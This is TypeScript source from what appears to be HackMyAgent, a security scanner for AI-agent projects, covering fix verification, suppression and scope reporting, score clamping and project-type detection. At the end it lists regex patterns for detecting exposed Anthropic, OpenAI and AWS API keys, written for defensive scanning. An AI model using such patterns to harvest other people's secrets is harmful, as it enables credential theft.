      // `--fix` that repaired nothing has nothing to verify.
      if (fixedFindings.length > 0) {
        // Re-run a targeted scan (no fix, just detect) to verify.
        //
        // Every option that decides which checks run comes from the run being
        // verified: built fresh, it inherited none of them and defaulted to
        // `standard`, so a `--fix --scan-depth quick` run was verified by checks
        // the user's run never ran.
        //
        // That includes `deep`. It was capped at `standard` while this run's
        // archive sat inside the tree: the verify scan has no backup context,
        // so its Layer 3 walked into the archive and sent the plaintext copies
        // of the credentials this run had just redacted. The archive is in the
        // backup store outside the tree now (`prepareArchiveStore` refuses a
        // store inside it), so a deep verify scan reads exactly the files the
        // user's next `--deep` scan reads, and nothing of the archive. Capped,
        // a fix whose Layer-3 finding persisted was confirmed by checks that
        // never looked (#386).
        const verifyScanner = new HardeningScanner();
        const verifyResult = await verifyScanner.scan({
          targetDir,
          autoFix: false,
          ignore: ignoredChecks.size > 0 ? [...ignoredChecks] : [],
          cliName: this.cliName,
          scanDepth,
          deep: options.deep,
          ignorePaths: options.ignorePaths,
          isNpmPackage: options.isNpmPackage,
          includeDist: options.includeDist,
          readHmaIgnore: options.readHmaIgnore,
        });

        // A finding's `file` is one stand-in for what can be a multi-file
        // issue: `PERM-001` reports `permissionIssues[0]`, the head of a
        // fixed-order array. When a fix lands on the head and fails on a
        // later entry, the head SHIFTS between the scan and the re-scan
        // ('secrets.json' -> '.env'), a key built from it stops matching,
        // and a fix that never landed is confirmed (HIGH-3).
        //
        // So compare on every path a finding covers, not just its
        // representative one. The union with `file` matters as much as
        // `details.files`: checks like GIT-001 point `file` at a constant
        // ('.gitignore') and use `details.files` for the evidence that
        // motivated it, so dropping either side can lose the still-failing
        // path. Union on both sides can only make verification stricter,
        // never looser — and under-claiming a repair is the safe direction.
        // Hoisted to `coveredFilesOf` so `.hmaignore` suppression uses the
        // SAME notion of "which paths does this finding speak for" that
        // verification does (#280) — the two disagreeing is what let one
        // ignored path delete a multi-file finding.
        const coveredFiles = (f: SecurityFindingDraft): string[] => this.coveredFilesOf(f);

        // Compare against the verify scan's UNFILTERED findings. Its
        // `findings` has already been through the user-facing filter below,
        // which drops paths matching `.hmaignore` — and it drops on `file`,
        // the very attribution that shifts. So a repo with `.env` in its
        // `.hmaignore` walked the still-failing finding straight out of the
        // list it was being compared against, and the union above confirmed a
        // chmod that never landed: `2/2 fixes confirmed`, 98/100, exit 0,
        // `.env` still 0644. Comparing a raw list against a filtered one is
        // the same asymmetry as comparing on a shifting key, one layer up.
        //
        // Ignoring a path suppresses reporting on it. It does not turn a fix
        // that failed there into a fix that succeeded — HMA still attempted
        // the write.
        const verifyFindings = verifyResult.allFindings ?? verifyResult.findings;

        // checkId -> every path still failing that check after the fix pass.
        const stillFailing = new Map<string, Set<string>>();
        for (const f of verifyFindings) {
          if (f.passed || f.fixed) continue;
          let bucket = stillFailing.get(f.checkId);
          if (!bucket) {
            bucket = new Set<string>();
            stillFailing.set(f.checkId, bucket);
          }
          for (const p of coveredFiles(f)) bucket.add(p);
        }

        for (const finding of fixedFindings) {
          const failingPaths = stillFailing.get(finding.checkId);
          const covered = coveredFiles(finding);
          finding.fixVerified = !failingPaths || !covered.some(p => failingPaths.has(p));
          if (finding.fixVerified) continue;

          finding.fixMessage = (finding.fixMessage || '') + ' [FIX NOT VERIFIED - issue may persist]';

          // The check did not pass, so stop saying it did.
          //
          // Thirteen checks report `passed: <check>Fixed` and flip `passed`
          // true the moment they apply a fix. This block is the authority
          // that learns the fix did not land, and until now it recorded that
          // only in `fixVerified` — a second field every consumer had to
          // remember to consult. `countsAgainstScore` does (it tests
          // `fixVerified` BEFORE `passed`), so the score counted the finding
          // and the clamp fired; every surface reading the raw field did not,
          // so the finding vanished from the report while the number it
          // caused stayed. Measured on a repo with an incomplete `.gitignore`
          // and a committable `credentials.json`:
          //
          //   Security  ━━━ 69/100  (score capped from 89 to 69 — verdict is
          //                          fail-direction)
          //   Verdict   Usable with caveats.
          //   ── Findings ──   1 low
          //
          // — the GIT-002 HIGH driving the cap reported nowhere. That is #259
          // inverted, and it only ever worked for `PERM-001`, which keeps
          // `passed: false` while fixing.
          //
          // Clearing it here fixes the findings block, the category summary,
          // the verdict, `--format asp`, the opt-in telemetry payload and
          // `secure-openclaw` at once, instead of teaching ~20 call sites a
          // two-field rule. `countsAgainstScore` is unaffected: its first
          // branch already returns true for this shape.
          finding.passed = false;

          // An unverified finding is now reported like any other outstanding
          // issue, so its location has to be true. The pre-fix `file` and
          // `message` describe the pre-fix tree: `PERM-001` names
          // 'secrets.json' — the file the run REPAIRED — while '.env', still
          // world-readable, is named nowhere. Re-point at the survivor.
          //
          // The re-scan is the authority. It is a real scan of the post-fix
          // tree, so its own finding for this check already carries the
          // correct file, message and evidence, computed by the check itself.
          // Copying beats re-deriving: checks disagree on what `file` means
          // (GIT-001 points at the '.gitignore' it would edit, PERM-001 at an
          // offending file), and only the check knows which.
          // `f.file` is required rather than assumed: today `scan()` returns
          // `filteredFindings`, which already drops fileless findings, but
          // re-pointing a finding at an undefined location would be worse
          // than leaving the stale one, so don't depend on that invariant.
          const survivors = verifyFindings.filter(
            f => f.checkId === finding.checkId
              && !f.passed && !f.fixed && !!f.file
              && coveredFiles(f).some(p => covered.includes(p)),
          );

          // Re-point only onto a path the report can actually show. The
          // filter below runs AFTER this block and drops ignored paths, so
          // re-pointing onto one would delete this finding from the report
          // outright — trading a false "verified" for a silent disappearance,
          // which is no better. When every survivor is ignored the finding
          // keeps its original attribution and still counts as unverified.
          const survivor = survivors.find(
            f => !this.isPathIgnored(f.file as string, allIgnoredPaths),
          );
          if (survivor) {
            finding.file = survivor.file;
            finding.line = survivor.line;
            finding.message = survivor.message;
            // Copied, not aliased — `verifyResult` is discarded here, and a
            // shared reference would let a later mutation reach both. Guarded
            // like `evidence`: an absent one must not erase real evidence.
            if (survivor.details) finding.details = { ...survivor.details };
            // Only when the survivor actually carries evidence — copying an
            // absent one would strip a field that is mandatory from v0.22.
            if (survivor.evidence) finding.evidence = survivor.evidence;
          }

          // The finding's own `manualFix` was built from the PRE-fix file
          // list, so it names files this run already repaired. Carry the
          // survivor's — recomputed against the post-fix tree — or drop it
          // rather than ship a stale command under a field documented as the
          // remedy to use.
          finding.manualFix = survivor?.manualFix;

          // `fix` names the auto-fix that just failed, so following it re-runs
          // the failure. Cite the manual equivalent the check supplies.
          finding.fix = finding.manualFix
            ?? 'Auto-fix did not resolve this. Apply the change manually, then re-scan to confirm.';
        }

        // Emitted after the report filter below, not here: this line counted
        // every fixed finding while the CLI's summary counts only the ones
        // that survive into `result.findings`, so a single run printed two
        // different denominators four lines apart — "Fix verification: 1/2
        // fixes confirmed" above "Attempted 1 fix, none confirmed". Both go
        // to the same reader, who is left deciding which number is wrong.
        reportFixVerification = fixedFindings.length > 0;
      }
    }

    // #384 — a credential finding inside a backup archive an earlier version
    // wrote into the tree gets the archive remediation whichever detector
    // produced it.
    await this.alignArchivedCredentialFixes(findings, targetDir);

    // Filter findings to only show real, actionable issues:
    // 1. Only failed checks (passed: false)
    // 2. Only checks with a file path (concrete findings, not generic advice)
    // 3. Only checks that apply to this project type (e.g., no SQL checks on MCP servers)
    //
    // What the USER suppressed is handled separately, below: those findings are
    // MARKED and kept, not dropped (#450). The three suppression predicates used
    // to sit in this filter, and because the score is computed from whatever
    // survives it, naming a check on the command line removed that check's
    // penalties and RAISED the score.
    let filteredFindings = findings.filter((f) => {
      // #458 — a not-applicable record carries no pass/fail state and never
      // renders: it names an absent subject, not a file. Stated here, at the
      // site that enforces it, so `result.findings` holds measured records
      // only (the Registry publish mapping and `isReportableFinding` rely on
      // that; an NA record reaches `allFindings` and nothing else).
      if (f.notApplicable || typeof f.passed !== 'boolean') return false;

      // Keep fixed findings (so users can see what was fixed)
      // Otherwise, only show failed checks
      if (!f.fixed && f.passed) return false;

      // Only show concrete findings (has a file path)
      if (!f.file) return false;

      // Only show checks relevant to this project type
      if (!this.findingAppliesTo(f, projectType)) return false;

      return true;
    });

    // #450 — user suppression, and the line between the two kinds of it.
    //
    // SUPPRESSING A CHECK ID is not a scope change. The check ran over the whole
    // tree and matched something; removing it removes a penalty. That is what
    // made `--ignore CONFIG-004` move `corpus/repo/buggy/leaky-env-example` from
    // 69/100 exit 1 to 98/100 exit 0 with the credential verdict gone and nothing
    // in the output naming the suppression. These are MARKED and kept, so the
    // score, the verdict band and every channel's exit code still see them, and
    // only the renderer drops them from the list.
    //
    // EXCLUDING A PATH is a scope change, and is scored as one. `test-fixtures/`
    // in an `.hmaignore` means "this part of the tree is not my product", which
    // is the same statement as scanning a subdirectory, and a smaller target
    // honestly scores differently. Treating it as a penalty to keep was measured
    // and rejected: it took HMA's own repo from 100/100 to 0/100 with 25 critical,
    // every one of them in deliberately-vulnerable fixtures that are excluded
    // from the published package. A number that is useless is not more honest
    // than a number that is scoped, PROVIDED the scope is disclosed — and the
    // disclosure is the half that was missing before, not the arithmetic.
    // `scan-soul`'s profile path is the precedent: skipped domains leave the
    // denominator and are named on a `Scope` line.
    //
    // So: path exclusions leave the scored set and are reported as scope;
    // check-ID suppressions stay in it and are reported as suppression.
    const pathExcluded: SecurityFindingDraft[] = [];
    const hmaAttribution = new Map<SecurityFindingDraft, number>();
    for (const f of filteredFindings) {
      if (ignoredChecks.has(f.checkId.toUpperCase())) {
        f.suppressed = true;
        f.suppressedBy = 'ignore-flag';
        continue;
      }
      // `matchHmaIgnore` holds the tier order (whole-path, then
      // `<path>:<CHECK>`, then `!<CHECK>`) and #280's re-pointing behaviour:
      // `retainAfterPathSuppression` keeps a multi-file finding while ANY
      // covered path survives, re-pointed onto a survivor. Only a finding
      // whose every covered path is ignored comes back as a scope channel.
      const m = matchHmaIgnore(f, hmaIgnore, options.ignorePaths || []);
      if (!m) continue;
      f.suppressed = true;
      f.suppressedBy = m.channel;
      if (m.line !== undefined) hmaAttribution.set(f, m.line);
      if (isScopeChannel(m.channel)) pathExcluded.push(f);
    }
    // Both kinds leave `findings`; they differ in what happens to the SCORE.
    //
    // The first cut of this fix kept check-ID-suppressed findings in the array
    // so that every scoring and exit path would inherit the correction for free.
    // That was measured and rejected. `findings` is not read only by renderers
    // and scorers: it also drives the `--fix` governance auto-fix, the Registry
    // publish payload, `allFindings` in `--json`, and the openclaw and nemoclaw
    // report paths. Leaving suppressed entries in it made `secure --fix --ignore
    // X` WRITE a SOUL.md for the suppressed check, and made `--json` ship the
    // suppressed finding's `evidence.lines[].content` — a plaintext credential —
    // two keys away from a disclosure record built to exclude exactly that. The
    // claimed failure mode, "a display site that forgets to filter is loud and
    // safe", was wrong: a forgotten site writes to disk and publishes to a
    // registry.
    //
    // So `findings` keeps its old meaning, every one of those consumers is
    // unchanged from 0.27.0, and the correction is applied where the defect
    // actually is — the score and the gate, via `suppressed`, which
    // `scoreWithSuppressed` adds back.
    const suppressed = summarizeSuppressed(
      filteredFindings.filter((f) => f.suppressedBy && !isScopeChannel(f.suppressedBy)),
    );
    const outOfScope = summarizeSuppressed(pathExcluded);

    // Per-rule match counts for the `.hmaignore` disclosure — over the same
    // findings, through the same `countsAgainstScore` gate, as the two Row
    // summaries above, so Σ matched per (checkId, channel) equals the Row
    // count (the cross-check the tests hold).
    const hmaTally = tallyHmaIgnoreMatches(
      filteredFindings,
      hmaAttribution,
      (f) => !!f.suppressed && countsAgainstScore(f),
    );
    const hmaignoreDisclosure = buildHmaIgnoreDisclosure(hmaIgnore, hmaTally.matchedByLine, hmaTally.excludedByLine);

    filteredFindings = filteredFindings.filter((f) => !f.suppressed);

    // #421 — which FAILED findings did the scanner silence on its own?
    //
    // Derived as a separate pass over the same inputs rather than folded into
    // the filter above, so the filter's behaviour is unchanged by inspection.
    // A finding counts here only if it failed, did not survive, and was not
    // suppressed at the USER's request — `--ignore` and `.hmaignore` are
    // disclosed through `ignored`, and re-reporting them would punish the user
    // for a choice they made.
    //
    // What remains splits in two, and the split matters more than the total:
    //
    //  - WITH a file: the check matched something in the tree and the finding
    //    was dropped anyway, because its prefix is out of scope for the
    //    detected project type. That is a real detection, hidden. It is the
    //    only kind that may withdraw a category's `clear`.
    //  - WITHOUT a file: the check reported the ABSENCE of a mitigation and
    //    has nothing to point at — "no rate limiting detected" on a library
    //    with no HTTP server. A clean three-file library carries ~45 of these,
    //    2 of them nominally critical. Nothing was found, so `clear` is not
    //    made false by them, and surfacing them by category would be a wall of
    //    FUD with no path forward. Counted, not named.
    const survived = new Set<SecurityFindingDraft>(filteredFindings);
    const suppressedFailures: Array<{
      checkId: string;
      name: string;
      category: string;
      severity: string;
    }> = [];
    let unevidencedFailures = 0;
    for (const f of findings) {
      // #458 — a not-applicable record has no pass/fail state and no severity:
      // without this guard it falls past `passed && !fixed` and (carrying no
      // `file`) is rolled up as an unevidenced FAILURE — a check that measured
      // nothing counted as a failure we suppressed.
      if (!isMeasured(f)) continue;
      if (f.passed && !f.fixed) continue;
      if (survived.has(f)) continue;
      if (ignoredChecks.has(f.checkId.toUpperCase())) continue;
      // One classifier for all three `.hmaignore` channels — a finding any of
      // them covers was withheld at the USER's request and is disclosed
      // through `suppressed`/`outOfScope`, not re-reported here.
      if (matchHmaIgnore(f, hmaIgnore, options.ignorePaths || [])) continue;
      if (!f.file) {
        unevidencedFailures++;
        continue;
      }
      // Identity only. No `file`, no `message` — see the field's contract.
      suppressedFailures.push({
        checkId: f.checkId,
        name: f.name,
        category: f.category,
        severity: f.severity,
      });
    }

    // Deliberately carries no counts. This line used to read "Fix
    // verification: 1/2 fixes confirmed" four lines above the CLI's
    // "Attempted 1 fix, none confirmed" — two denominators for one run,
    // printed to the same reader, who is left deciding which is wrong.
    //
    // The scanner cannot fix that by counting more carefully, because it
    // cannot know what its caller will drop afterwards: `cli.ts` re-filters
    // `result.findings` with `!f.passed` at five recalculation sites, which
    // discards a SUCCESSFULLY fixed finding (`passed: true, fixed: true`)
    // that this filter deliberately keeps. So the count belongs where the
    // display is. The CLI's summary block already reports verified and
    // unconfirmed accurately; this is progress, not data.
    if (reportFixVerification && options.onProgress) {
      options.onProgress('Verifying applied fixes...');
    }

    // #450 — the scored set is the reported findings PLUS the penalties of the
    // check IDs the caller suppressed. Suppressing a check is a display choice;
    // it does not make the tree safer, and before this it moved
    // `corpus/repo/buggy/leaky-env-example` from 69/100 exit 1 to 98/100 exit 0.
    // Path exclusions are NOT here: those are a scope statement and are reported
    // separately on `outOfScope`.
    const scoredFindings = [
      ...filteredFindings,
      ...(expandSuppressed(suppressed) as unknown as SecurityFindingDraft[]),
    ];

    // Calculate score (only on applicable findings, plus suppressed penalties)
    const { score: rawScore, maxScore } = this.calculateScore(scoredFindings);

    // #259 governance floor. A SOUL-only governance subversion barely dents
    // the infra-weighted composite, so `secure` on the malicious
    // permissive-overrides-soul fixture printed 76/100 — the green "good"
    // band — directly above `Verdict  Not safe as-is.` The direction contract
    // held everywhere else (exit 1, red verdict, findings listed); only the
    // number disagreed, and the number is what a reader anchors on.
    //
    // The clamp is applied here rather than at render time so `--json` and
    // the Registry carry the same figure the terminal shows; a display-only
    // fix would leave every programmatic consumer reading 76. `rawScore` is
    // preserved, so this adds information rather than destroying it — the
    // same shape as the scan-soul #206/#251 clamp.
    const { score, clamped: scoreClamped } = clampScoreToVerdictBand(rawScore, scoredFindings);

    // #383 — attribute every finding inside the archive base an earlier version
    // wrote into this tree (`<target>/.hackmyagent-backup`), so the report can
    // say where those findings sit and what moves them. `--fix` no longer
    // writes there (#376), and an archive already there is scanned and scored
    // like any other content of the tree. Attribution only: nothing here moves
    // the score, the verdict or a finding, and `isInsideArchiveBase` answers
    // `yes` only for the target's own base, so a directory named
    // `.hackmyagent-backup` elsewhere in the tree is untouched.
    for (const f of findings) {
      if (!f.file) continue;
      if ((await this.isInsideArchiveBase(path.resolve(targetDir, f.file), targetDir)) === 'yes') {
        f.inArchive = true;
      }
    }

    // In dry-run mode, mark fixable failed findings with wouldFix
    if (dryRun && autoFix) {
      for (const finding of filteredFindings) {
        if (!finding.passed && finding.fixable) {
          finding.wouldFix = true;
        }
      }
    }

    // Determine if all fixes completed successfully (atomic). #608 — a fix the
    // verification pass disproved did not complete, so it cannot count toward
    // an all-completed claim, and the flag must agree with `fixVerified` on the
    // findings in the same document.
    const hasFixedFindings = filteredFindings.some((f) => confirmedFix(f));
    const anyDisproved = filteredFindings.some((f) => f.fixed && f.fixVerified === false);
    const atomicFix = shouldFix ? !fixFailed && hasFixedFindings && !anyDisproved : undefined;

    // Route point 4. Both returned arrays are filters of `findings`, so a draft
    // that survives both used to be THE SAME OBJECT in each — `filteredFindings`
    // is `findings.filter(...)` (:3122, :3204) and `dropPathlessNoiseFloor` is
    // another filter over `findings`.
    //
    // Emitting each array independently would quietly end that. `emitFinding`
    // returns a new object, so the two channels would hold separate copies and a
    // post-scan mutation of `result.findings[i]` would stop reaching
    // `result.allFindings` — `cli.ts:11630` demotes severity exactly that way.
    // No consumer depends on it today (`eval` never reads `allFindings`, and the
    // `secure` path re-derives both from one array at `cli.ts:4718`), so this is
    // a latent hazard rather than a live defect — but it is one a future reader
    // would have no way to see, and preserving identity costs a Map.
    //
    // #1010 — what the walkers' `dist/` skip left out, named so a caller can
    // tell "nothing examined" from "nothing found". Nothing to name when the
    // run walked `dist/`.
    const skippedDirectories = this.includeDist ? [] : await skippedDistDirectories(targetDir, allIgnoredPaths);
    // The top-level FIFOs, sockets and devices the root-reading checks did
    // not open (`isRegularFileEntry`), named for the same reason.
    const skippedEntries = await skippedTopLevelEntries(targetDir, allIgnoredPaths);

    // It also halves the work: a finding in both channels is redacted once.
    const emitted = new Map<SecurityFindingDraft, ReturnType<typeof emitFinding>>();
    const emitOnce = (f: SecurityFindingDraft) => {
      const seen = emitted.get(f);
      if (seen) return seen;
      const fresh = emitFinding(f);
      emitted.set(f, fresh);
      return fresh;
    };

    return {
      timestamp: new Date(),
      platform,
      projectType,
      // Route point 4: the last construction before any channel. Everything
      // above this line is a DRAFT — the 68 accumulators, the 65 check methods
      // that fill them, and every helper that filters, scores or enriches them
      // — and the two redaction fields do not exist until here. `scan()`'s
      // return is the narrowest point that covers the 253 `scanner.ts` literals
      // plus `assembly-scanner`, `external-scanner` and `nanomind-analyzer`.
      findings: filteredFindings.map(emitOnce),
      // allFindings is consumed by benchmark, OASB-2 composite, and the
      // corpus release-smoke harness. Drop true noise-floor findings —
      // pathless failed findings whose check doesn't apply to this
      // project type (issue #131 / #130). Pathless findings whose check
      // DOES apply (a check that found real evidence but failed to
      // attribute a file) are preserved as legitimate detections.
      // `allFindings` is a SECOND channel, not a view of the first: benchmark,
      // the OASB-2 composite and the corpus release-smoke harness read it, and
      // two of the four measured JSON leak paths were under `$.allFindings[…]`.
      // It emits independently for that reason.
      allFindings: dropPathlessNoiseFloor(findings, projectType).map(emitOnce),
      score,
      rawScore,
      scoreClamped,
      maxScore,
      backupPath,
      dryRun: dryRun && autoFix ? true : undefined,
      atomicFix,
      ignored: ignoredChecks.size > 0 ? Array.from(ignoredChecks) : undefined,
      // #450 — findings an `.hmaignore` path rule put out of scope. They are NOT
      // in `findings` and NOT in the score, and this is the only record that the
      // scan was narrowed, so it is what makes the narrowing non-silent.
      outOfScope: outOfScope.length > 0 ? outOfScope : undefined,
      // #450 — the check IDs the caller suppressed. NOT in `findings` (that
      // array feeds --fix, publish and every report format), but their
      // penalties ARE in `score`, and every later re-score must add them back
      // via `expandSuppressed` or the laundering returns.
      suppressed: suppressed.length > 0 ? suppressed : undefined,
      // The per-rule `.hmaignore` disclosure. Present iff the FILE is present
      // (rules empty, all-error and matched-nothing included), absent
      // otherwise — so a document from a tree without the file is
      // byte-identical to one from before this key existed. CLI-local:
      // `secure --json` spreads `...result`; no wire builder reads it.
      hmaignore: hmaignoreDisclosure,
      // #1033 — fix writes an `.hmaignore` rule refused, each with its rule
      // line. Absent when none was, so an unchanged run is an unchanged document.
      ...(this.fixWritesExcluded.length > 0
        ? { fixWritesExcluded: this.fixWritesExcluded.map((e) => ({ ...e, checkIds: [...e.checkIds] })) }
        : {}),
      semanticAnalysis: (layer2Count > 0 || layer3Count > 0) ? {
        layer2Findings: layer2Count,
        layer3Findings: layer3Count,
        llmCost,
        cachedResults,
      } : undefined,
      // What this run actually examined, measured rather than configured.
      // The renderer derives the Categories / Checks lines from this, so a
      // category with no executed check can no longer print as clear.
      coverage: {
        filesExamined: this.coverage.filesExamined,
        executions: this.coverage.records,
        truncations: this.coverage.caps,
        // Counts, never paths — a single-file scan normalises its target into
        // a generated temp directory, and emitting read paths leaked that name.
        filesReadByCategory: this.coverage.categoryFileCounts(),
        // The decode bound, and what the pass did under it. Counts only, same
        // rule as the line above — the decoded text reaches the user through
        // the findings that name it, never through this block.
        decode: this.coverage.decode,
        suppressedFailures,
        unevidencedFailures,
        // Counts and errno codes, never paths — same rule as the line above.
        // Every recorded unread input, deliberately unscoped: a path rule
        // cannot make an unread file read, and `retainAfterPathSuppression`
        // keeps the matching finding visible for the same reason. This is the
        // number `cli.ts` settles the exit code on (#590).
        unreadableInputs: this.allUnreadableInputs(),
        // #1010 — absent when no `dist/` was skipped, so a tree without one
        // produces the document it produced before this key existed.
        ...(skippedDirectories.length > 0 ? { skippedDirectories } : {}),
        // Absent when every top-level entry is a regular file, a directory or
        // a link to one, so such a tree produces the document it did before.
        ...(skippedEntries.length > 0 ? { skippedEntries } : {}),
        // Env and config files deep analysis did not send, by design. Absent
        // when there were none, so a run without --deep is an unchanged
        // document. Target-relative paths, never the target itself.
        ...(this.coverage.withheldFromLayer3.length > 0
          ? { withheldFromLayer3: this.coverage.withheldFromLayer3 }
          : {}),
      },
      // Links the scan refused to follow, with the retarget instruction.
      // Absent when nothing was withheld, so an unchanged tree produces an
      // unchanged document.
      ...(this.coverage.withheldLinks.length > 0
        ? { withheldLinks: withheldLinkRecords(this.coverage.withheldLinks, this.cliName) }
        : {}),
      // #536 — present only when the history was asked for and read.
      ...(history ? { history } : {}),
    };
  }

  /**
   * The structural seam's `confineTo`, built from the active ledger's root
   * set so the two mechanisms cannot disagree about where the tree ends. A
   * withhold the seam decides on its own lands on the same ledger channel.
   */
  private structuralConfinement(): { roots: string[]; onWithheld: (rel: string, resolved: string) => void } {
    return {
      roots: [...this.coverage.confinementRoots],
      onWithheld: (rel, resolved) => { this.coverage.noteWithheldLink(rel, resolved, 'readFile'); },
    };
  }

  private async detectPlatform(targetDir: string): Promise<string> {
    const platforms: string[] = [];

    try {
      await fs.access(path.join(targetDir, 'CLAUDE.md'));
      platforms.push('claude-code');
    } catch {}

    try {
      await fs.access(path.join(targetDir, '.cursor'));
      platforms.push('cursor');
    } catch {}

    // #637 — either root spelling marks the tree as MCP-configured.
    for (const name of ROOT_MCP_CONFIG_FILES) {
      try {
        await fs.access(path.join(targetDir, name));
        if (!platforms.includes('mcp')) {
          platforms.push('mcp');
        }
      } catch {}
    }

    try {
      await fs.access(path.join(targetDir, '.claude'));
      if (!platforms.includes('claude-code')) {
        platforms.push('claude-code');
      }
    } catch {}

    // OpenClaw detection
    try {
      await fs.access(path.join(targetDir, '.openclaw'));
      if (!platforms.includes('openclaw')) {
        platforms.push('openclaw');
      }
    } catch {}

    try {
      await fs.access(path.join(targetDir, '.moltbot'));
      if (!platforms.includes('openclaw')) {
        platforms.push('openclaw');
      }
    } catch {}

    try {
      await fs.access(path.join(targetDir, '.clawdbot'));
      if (!platforms.includes('openclaw')) {
        platforms.push('openclaw');
      }
    } catch {}

    // Check for openclaw.json
    try {
      await fs.access(path.join(targetDir, 'openclaw.json'));
      if (!platforms.includes('openclaw')) {
        platforms.push('openclaw');
      }
    } catch {}

    // Check for SKILL.md files (OpenClaw skill project)
    try {
      const files = await fs.readdir(targetDir);
      if (files.some(f => f === 'SKILL.md' || f.endsWith('.skill.md'))) {
        if (!platforms.includes('openclaw')) {
          platforms.push('openclaw');
        }
      }
    } catch {}

    if (platforms.length === 0) {
      return 'generic';
    }

    return platforms.join('+');
  }

  /**
   * Detect the project type based on package.json and project structure
   */
  private async detectProjectType(targetDir: string): Promise<ProjectType> {
    // Check for OpenClaw project indicators (check first as it's more specific)
    const openclawIndicators = ['.openclaw', '.moltbot', '.clawdbot', 'SKILL.md', 'HEARTBEAT.md', 'openclaw.json'];
    for (const indicator of openclawIndicators) {
      try {
        await fs.access(path.join(targetDir, indicator));
        return 'openclaw';
      } catch {}
    }

    // Check for *.skill.md files at root level (OpenClaw skill project)
    try {
      const files = await fs.readdir(targetDir);
      if (files.some(f => f.endsWith('.skill.md'))) {
        return 'openclaw';
      }
    } catch {}

    // Check for skills/ subdirectory with SKILL.md files (common OpenClaw layout)
    try {
      await fs.access(path.join(targetDir, 'skills'));
      return 'openclaw';
    } catch {}

    try {
      const pkgPath = path.join(targetDir, 'package.json');
      const content = await fs.readFile(pkgPath, 'utf-8');
      const pkg = JSON.parse(content);

      // Check dependencies for framework detection
      const allDeps = {
        ...pkg.dependencies,
        ...pkg.devDependencies,
      };

      // Check for MCP server BEFORE cli -- MCP servers often have bin fields
      if (
        allDeps['@modelcontextprotocol/sdk'] ||
        allDeps['mcp'] ||
        pkg.name?.includes('mcp')
      ) {
        return 'mcp';
      }

      // Check for SDK/API client packages (requires 2+ signals).
      // Must run before CLI check: some SDKs ship CLI shims (e.g., openai)
      // but are primarily libraries.
      if (this.detectSDKPackage(pkg, allDeps)) {
        return 'sdk';
      }

      // Check if it's a CLI tool (has bin field)
      if (pkg.bin) {
        return 'cli';
      }

      // Check for web frameworks
      if (
        allDeps['react'] ||
        allDeps['vue'] ||
        allDeps['svelte'] ||
        allDeps['@angular/core'] ||
        allDeps['next'] ||
        allDeps['nuxt']
      ) {
        return 'webapp';
      }

      // Check for API frameworks
      if (
        allDeps['express'] ||
        allDeps['fastify'] ||
        allDeps['koa'] ||
        allDeps['hapi'] ||
        allDeps['@hapi/hapi'] ||
        allDeps['restify']
      ) {
        return 'api';
      }

      // Default to library if it has main/exports but no clear type
      if (pkg.main || pkg.exports || pkg.module) {
        return 'library';
      }
    } catch {
      // No package.json or invalid JSON
    }

    // Check for Python projects
    try {
      const setupPath = path.join(targetDir, 'setup.py');
      await fs.access(setupPath);
      return 'library';
    } catch {}

    try {
      const pyprojectPath = path.join(targetDir, 'pyproject.toml');
      const content = await fs.readFile(pyprojectPath, 'utf-8');
      if (content.includes('fastapi') || content.includes('flask') || content.includes('django')) {
        return 'api';
      }
      return 'library';
    } catch {}

    // Default to library for generic projects
    return 'library';
  }

  /**
   * Detect if a package is an SDK/API client. Requires 2+ independent
   * signals to avoid false positives (a random library with axios isn't
   * necessarily an SDK).
   */
  private detectSDKPackage(
    pkg: Record<string, unknown>,
    allDeps: Record<string, string>,
  ): boolean {
    const name = ((pkg.name as string) ?? '').toLowerCase();
    const desc = ((pkg.description as string) ?? '').toLowerCase();
    const keywords = (pkg.keywords as string[]) ?? [];

    // Signal 1: Package name contains SDK/client indicators
    const nameSignals = ['/sdk', '-sdk', '-client', 'api-client', '-api']
      .some(s => name.includes(s)) || name.endsWith('sdk');

    // Signal 2: Description mentions SDK/client/wrapper/library-for-API patterns
    const descSignals = [
      'sdk', 'client library', 'api client', 'api wrapper', 'official client',
      'library for the', 'library for', 'client for the', 'client for',
    ].some(s => desc.includes(s)) && desc.includes('api');

    // Signal 3: Has library exports (main/exports). SDKs may also ship CLI
    // shims, so we don't exclude on bin presence.
    const hasLibraryExports = !!(pkg.main || pkg.exports || pkg.module);

    // Signal 4: Depends on HTTP clients
    const httpDeps = ['node-fetch', 'axios', 'got', 'undici', 'cross-fetch', 'ky', 'superagent']
      .some(d => d in allDeps);

    // Signal 5: Keywords include sdk/client
    const kwSignals = keywords.some(k =>
      ['sdk', 'client', 'api-client', 'wrapper'].includes(k.toLowerCase()),
    );

    // Signal 6: Description pattern "for the X API" -- strong signal that
    // this is an API client library
    const forApiPattern = /\bfor\s+the\s+\w+\s+api\b/i.test(desc) ||
      /\b(official|typescript|javascript|node)\s+\w*\s*(library|client|sdk)\b/i.test(desc);

    const signalCount = [
      nameSignals,
      descSignals,
      hasLibraryExports && httpDeps,
      kwSignals,
      forApiPattern && hasLibraryExports,
    ].filter(Boolean).length;
    return signalCount >= 2;
  }

  /**
   * Check if a finding applies to the given project type.
   *
   * Delegates to the exported `findingAppliesTo` so the scanner's own filter
   * and the CLI's post-NanoMind-merge filter cannot drift apart. They were two
   * separate copies of the same loop; the copies agreed by luck, and only one
   * of them would have been fixed (#421).
   */
  findingAppliesTo(finding: SecurityFindingDraft, projectType: ProjectType): boolean {
    return findingAppliesTo(finding, projectType);
  }

  /**
   * Whether a finding would be reported at all — the same three conditions
   * `scanInner` gates on, exposed for the same reason `findingAppliesTo` is
   * (#457). Five CLI call sites had re-spelled this predicate by hand and
   * `reapplyIgnoreFilters` had not, so the suppression accounting disagreed with
   * the display set about what a suppression could possibly withhold.
   */
  isReportableFinding(finding: SecurityFindingDraft, projectType: ProjectType): boolean {
    return isReportableFinding(finding, projectType);
  }

  private async checkCredentialExposure(
    targetDir: string,
    autoFix: boolean
  ): Promise<SecurityFindingDraft[]> {
    const findings: SecurityFindingDraft[] = [];
    const envVarsToAdd: Set<string> = new Set();

    // Credential patterns with their env var names (stricter to avoid false positives)
    const credentialPatterns = [
      { name: 'Anthropic API Key', pattern: /sk-ant-api\d{2}-[a-zA-Z0-9_-]{20,}/g, envVar: 'ANTHROPIC_API_KEY' },
      { name: 'OpenAI API Key', pattern: /sk-proj-[a-zA-Z0-9]{20,}/g, envVar: 'OPENAI_API_KEY' },
      { name: 'OpenAI API Key', pattern: /sk-[a-zA-Z0-9]{48,}/g, envVar: 'OPENAI_API_KEY' },
      { name: 'AWS Access Key', pattern: /AKIA[0-9A-Z]{16}/g, envVar: 'AWS_ACCESS_KEY_ID' },
